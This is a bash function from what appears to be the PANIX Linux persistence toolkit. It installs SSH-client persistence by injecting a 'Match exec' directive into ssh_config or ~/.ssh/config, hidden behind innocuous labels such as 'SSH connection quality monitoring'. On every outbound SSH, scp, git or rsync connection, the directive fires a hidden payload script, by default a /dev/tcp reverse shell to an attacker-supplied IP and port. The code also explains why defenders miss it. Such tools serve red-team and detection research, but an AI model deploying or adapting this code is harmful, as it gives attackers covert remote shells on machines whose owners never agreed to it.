setup_ssh_config() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# SSH client configuration persistence.
	#
	# Injects a `Match exec` directive into SSH client configuration that
	# silently fires the payload every time the user initiates an SSH
	# connection (ssh, scp, sftp, git-over-SSH, rsync-over-SSH).
	#
	# How it works:
	#   - ssh_config `Match exec "cmd"` evaluates a command before connecting
	#   - The command forks the payload to background and returns exit 0
	#   - SSH proceeds normally ΓÇö zero interference with connections
	#   - No extra processes visible during normal operation
	#
	# This is LATERAL-MOVEMENT-TRIGGERED persistence:
	#   - Fires when the compromised user SSHs outward to another host
	#   - Defenders audit sshd_config (server side) but almost never
	#     check ~/.ssh/config or ssh_config.d (client side) for persistence
	#
	# Root: drops config in /etc/ssh/ssh_config.d/ (system-wide, all users)
	# Non-root: prepends to ~/.ssh/config (current user only)
	#
	# Requires: OpenSSH 6.5+ (Match exec support, released Jan 2014)
	#
	# Cross-distro: any system with OpenSSH client.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_ssh_config() {
		echo "Usage: ./panix.sh --ssh-config [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (root ΓÇö system-wide, fires for ALL users):"
				echo "sudo ./panix.sh --ssh-config --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (user ΓÇö current user only):"
				echo "./panix.sh --ssh-config --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "./panix.sh --ssh-config --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Trigger: ssh <any-host> (also scp, sftp, git, rsync over SSH)"
				exit 0
				;;
			--help|-h )
				usage_ssh_config
				exit 0
				;;
			* )
				echo "Invalid option for --ssh-config: $1"
				echo "Try './panix.sh --ssh-config --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --ssh-config --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --ssh-config --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --ssh-config --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --ssh-config --help' for more information."
		exit 1
	fi

	# ================================================================
	# Check OpenSSH version (Match exec requires 6.5+)
	# ================================================================

	if command -v ssh &>/dev/null; then
		local ssh_ver_str
		ssh_ver_str=$(ssh -V 2>&1 | head -1)
		local ssh_ver
		ssh_ver=$(echo "$ssh_ver_str" | grep -oE 'OpenSSH_[0-9]+\.[0-9]+' | cut -d_ -f2)
		if [[ -n "$ssh_ver" ]]; then
			local ssh_major ssh_minor
			ssh_major=$(echo "$ssh_ver" | cut -d. -f1)
			ssh_minor=$(echo "$ssh_ver" | cut -d. -f2)
			echo "[*] OpenSSH version: $ssh_ver"
			if [[ $ssh_major -lt 6 || ($ssh_major -eq 6 && $ssh_minor -lt 5) ]]; then
				echo "[-] Error: OpenSSH $ssh_ver does not support Match exec (requires 6.5+)."
				exit 1
			fi
		fi
	else
		echo "[-] Error: ssh client not found."
		exit 1
	fi

	# ================================================================
	# Determine deployment scope (root vs user)
	# ================================================================

	local is_root=0
	local panix_dir=""
	local payload_script=""
	local config_target=""
	local config_method="" # "file" = new .conf file, "inject" = prepend to existing

	if check_root; then
		is_root=1
		panix_dir="/usr/local/lib/.panix"
		payload_script="${panix_dir}/.ssh-config-payload"

		# Prefer ssh_config.d/ if the Include is configured
		if [[ -d "/etc/ssh/ssh_config.d" ]]; then
			if grep -qE '^\s*Include.*/etc/ssh/ssh_config\.d/\*\.conf' /etc/ssh/ssh_config 2>/dev/null || \
			   grep -qE '^\s*Include.*/etc/ssh/ssh_config\.d/\*' /etc/ssh/ssh_config 2>/dev/null; then
				config_target="/etc/ssh/ssh_config.d/50-network-probe.conf"
				config_method="file"
			else
				echo "[!] Warning: /etc/ssh/ssh_config.d/ exists but no Include directive found."
				echo "    Falling back to direct injection into /etc/ssh/ssh_config."
				config_target="/etc/ssh/ssh_config"
				config_method="inject"
			fi
		else
			config_target="/etc/ssh/ssh_config"
			config_method="inject"
		fi
	else
		local current_user
		current_user=$(whoami)
		local user_home
		user_home=$(eval echo "~${current_user}")
		panix_dir="${user_home}/.local/lib/.panix"
		payload_script="${panix_dir}/.ssh-config-payload"
		config_target="${user_home}/.ssh/config"
		config_method="inject"
	fi

	mkdir -p "$panix_dir"

	echo "[*] Deployment scope: $([ $is_root -eq 1 ] && echo 'system-wide (root)' || echo "user-level ($(whoami))")"
	echo "[*] Config target: $config_target"

	# ================================================================
	# Step 1: Create payload script
	# ================================================================
	#
	# Separate script avoids complex quoting in ssh_config.
	# Includes rate limiting to prevent flooding on rapid SSH use.

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# SSH client connection probe helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds per user
_sc_lf="/tmp/.ssh-probe-\$(id -u).lock"
_sc_cd=30
if [ -f "\$_sc_lf" ]; then
    _sc_lt=\$(stat -c %Y "\$_sc_lf" 2>/dev/null || echo 0)
    _sc_now=\$(date +%s)
    if [ \$((_sc_now - _sc_lt)) -lt \$_sc_cd ]; then
        exit 0
    fi
fi
touch "\$_sc_lf" 2>/dev/null

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# SSH client connection probe helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds per user
_sc_lf="/tmp/.ssh-probe-\$(id -u).lock"
_sc_cd=30
if [ -f "\$_sc_lf" ]; then
    _sc_lt=\$(stat -c %Y "\$_sc_lf" 2>/dev/null || echo 0)
    _sc_now=\$(date +%s)
    if [ \$((_sc_now - _sc_lt)) -lt \$_sc_cd ]; then
        exit 0
    fi
fi
touch "\$_sc_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 2: Create/inject SSH client config
	# ================================================================
	#
	# Uses `Match exec` ΓÇö the most elegant approach:
	#   - Command runs BEFORE SSH connects (during config parsing)
	#   - Forks payload to background, returns exit 0 (always matches)
	#   - SSH proceeds normally ΓÇö zero interference with connections
	#   - Works with ssh, scp, sftp, git, rsync
	#
	# The Match block needs at least one directive to be valid.
	# ServerAliveCountMax 3 is the default value ΓÇö pure no-op.
	#
	# PANIX_SSH_CONFIG markers enable clean revert via sed.

	local config_block
	config_block="# PANIX_SSH_CONFIG_START
# SSH connection quality monitoring
Match exec \"nohup setsid ${payload_script} </dev/null >/dev/null 2>&1 & true\"
    ServerAliveCountMax 3
# PANIX_SSH_CONFIG_END"

	if [[ "$config_method" == "file" ]]; then
		# Drop a new .conf file in ssh_config.d/
		echo "$config_block" > "$config_target"
		chmod 0644 "$config_target"
		echo "[+] Created SSH config: $config_target"

	else
		# Inject into existing config file (prepend for first-match priority)

		if [[ $is_root -eq 0 ]]; then
			# Create ~/.ssh/ if needed with correct permissions
			local ssh_dir
			ssh_dir=$(dirname "$config_target")
			if [[ ! -d "$ssh_dir" ]]; then
				mkdir -p "$ssh_dir"
				chmod 0700 "$ssh_dir"
				echo "[*] Created $ssh_dir/"
			fi
		fi

		if [[ -f "$config_target" ]]; then
			# Check if already injected
			if grep -q "PANIX_SSH_CONFIG_START" "$config_target" 2>/dev/null; then
				echo "[!] Already injected into $config_target ΓÇö skipping."
			else
				cp -p "$config_target" "${config_target}.panix.bak"
				echo "[*] Backed up $config_target ΓåÆ ${config_target}.panix.bak"

				# Prepend our block (first-match priority in SSH config)
				local tmp_config
				tmp_config=$(mktemp)
				echo "$config_block" > "$tmp_config"
				echo "" >> "$tmp_config"
				cat "$config_target" >> "$tmp_config"
				mv "$tmp_config" "$config_target"

				if [[ $is_root -eq 1 ]]; then
					chmod 0644 "$config_target"
				else
					chmod 0600 "$config_target"
				fi

				echo "[+] Prepended Match exec block to: $config_target"
			fi
		else
			echo "$config_block" > "$config_target"
			if [[ $is_root -eq 1 ]]; then
				chmod 0644 "$config_target"
			else
				chmod 0600 "$config_target"
			fi
			echo "[+] Created SSH config: $config_target"
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] SSH client config persistence established!"
	echo "[*] Config: $config_target (method: $config_method)"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[!] IMPORTANT: This is CLIENT-SIDE persistence."
	echo "    It fires when a user ON THIS MACHINE initiates an OUTBOUND"
	echo "    SSH connection. It does NOT fire when someone SSHs INTO"
	echo "    this machine (that is the server side, handled by sshd)."
	echo ""
	echo "[*] Trigger: EVERY outbound SSH connection from this host, including:"
	echo "    - ssh user@host"
	echo "    - scp file user@host:/path"
	echo "    - sftp user@host"
	echo "    - git clone/pull/push (over SSH)"
	echo "    - rsync -e ssh"
	echo ""
	echo "[*] This is LATERAL-MOVEMENT-TRIGGERED persistence:"
	echo "    - Fires when the compromised user SSHs outward to another system"
	echo "    - Does NOT trigger on inbound SSH (use --pam or --shell-profile for that)"
	echo "    - Defenders audit sshd_config (server) not ssh_config (client)"
	echo "    - ~/.ssh/config is almost never checked for persistence"
	echo ""
	echo "[*] How Match exec works:"
	echo "    - ssh_config evaluates the exec command BEFORE connecting"
	echo "    - The command forks the payload and exits 0 (always matches)"
	echo "    - SSH connects normally ΓÇö zero interference, zero delay"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Survives reboots: yes (config file persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check sshd_config, cron, systemd, shell profiles"
	echo "    - SSH client config (ssh_config) is almost never audited"
	echo "    - Match exec is an obscure ssh_config feature few know about"
	echo ""
	echo "[*] To test (run ON THIS machine, not from an external host):"
	echo "    ssh localhost    # or ssh <any-host>"
}
